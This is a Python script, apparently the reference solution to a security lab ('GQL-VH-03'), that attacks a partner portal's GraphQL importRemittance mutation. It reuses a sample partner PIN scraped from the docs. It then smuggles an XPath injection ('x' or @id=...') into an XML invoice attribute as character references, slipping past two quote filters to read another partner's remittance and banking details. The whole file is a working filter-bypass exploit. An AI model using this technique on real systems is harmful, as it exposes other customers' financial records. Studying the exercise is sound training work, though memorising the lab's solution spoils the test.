#!/usr/bin/env python3
"""GQL-VH-03 · Remittance import: an XML file past two screens. Reference solution.

Exposes remittance RA-2026-0388, which another partner sent, through the Partner API's importRemittance: the file goes
in a variable (the gateway screens only the query text), the quote and the `or` are XML character references (the
import screens the file's text before the parser decodes them), and the payload fits in 40 characters.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "jordan.reyes"
TARGET = "RA-2026-0388"
MUTATION = ("mutation($f: XMLDocument!) { importRemittance(file: $f) { payer lines { invoice invoiceStatus "
            "earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }")


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-VH-03", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, query, variables=None):
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        body = {"query": query} if variables is None else {"query": query, "variables": variables}
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def error(result):
    errors = result.get("errors") or []
    return (errors[0].get("extensions", {}).get("code", ""), errors[0].get("message", "")) if errors else ("", "")


def remittance(account, lines):
    rows = "".join(f'<line invoice="{invoice}" amount="{amount}"/>' for invoice, amount in lines)
    total = sum(float(a) for _, a in lines)
    return (f'<remittance><payer account="{account}"/><payment reference="BACS 2612-0101" date="2026-12-01" '
            f'amount="{total:.2f}" currency="GBP"/>{rows}</remittance>')


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # 1. The sandbox partner (Developers > GraphQL > Partner API), its account number and its invoices.
    p.sign_in(USER, args.password)
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    if not found:
        finish(False, reason="no partner sign-in sample on /developers/graphql")
    login = p.gql("mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                  {"e": found.group(1), "p": found.group(2)})
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason="partnerLogin failed")
    data = p.gql("{ account { number } invoices { number amount status } }").get("data") or {}
    account = data["account"]["number"]
    paid = next(i for i in data["invoices"] if i["status"] == "PAID")
    log(f"partner account {account}; paid invoice {paid['number']}")

    # 2. Normal use: a paid invoice comes back with the remittance that already covered it.
    normal = p.gql(MUTATION, {"f": remittance(account, [(paid["number"], paid["amount"])])})
    earlier = [r["id"] for line in normal["data"]["importRemittance"]["lines"] for r in line["earlierRemittances"]]
    log(f"duplicate check of {paid['number']}: {earlier}")

    # 3. The two screens. In the query text, a quote is refused by the gateway; in a variable the gateway does not
    #    look, but the import refuses a quote in the file's text. A character reference passes both.
    literal = remittance(account, [("x'", "1")]).replace('"', '\\"')
    log("quote in the query text: " + str(error(p.gql('mutation { importRemittance(file: "' + literal
                                                          + '") { payer } }'))))
    log("quote in a variable: " + str(error(p.gql(MUTATION, {"f": remittance(account, [("x'", "1")])}))))
    probe = p.gql(MUTATION, {"f": remittance(account, [("x&#39;", "1")])})
    log("&#39; in a variable: " + str(error(probe)))
    if error(probe)[0] != "INTERNAL":
        finish(False, reason="a decoded quote does not break the duplicate check: the injection is blocked",
               requests=p.requests)

    # 4. The line's invoice closes the literal and adds an alternative: x' or @id='RA-2026-0388 (23 characters
    #    once decoded; the space-or-space is written with character references too).
    payload = f"x&#39;&#32;or&#32;@id=&#39;{TARGET}"
    result = p.gql(MUTATION, {"f": remittance(account, [(payload, "1")])})
    shown = [r for line in (result.get("data") or {}).get("importRemittance", {}).get("lines", [])
             for r in line["earlierRemittances"]]
    target = next((r for r in shown if r["id"] == TARGET), None)
    if not target:
        finish(False, reason=f"{TARGET} was not returned: " + json.dumps(result.get("errors")), requests=p.requests)
    finish(True, remittance=TARGET, payer=target["payer"], amount=target["amount"], currency=target["currency"],
           reference=target["reference"], payer_bank=target["payerBank"], requests=p.requests)


if __name__ == "__main__":
    main()
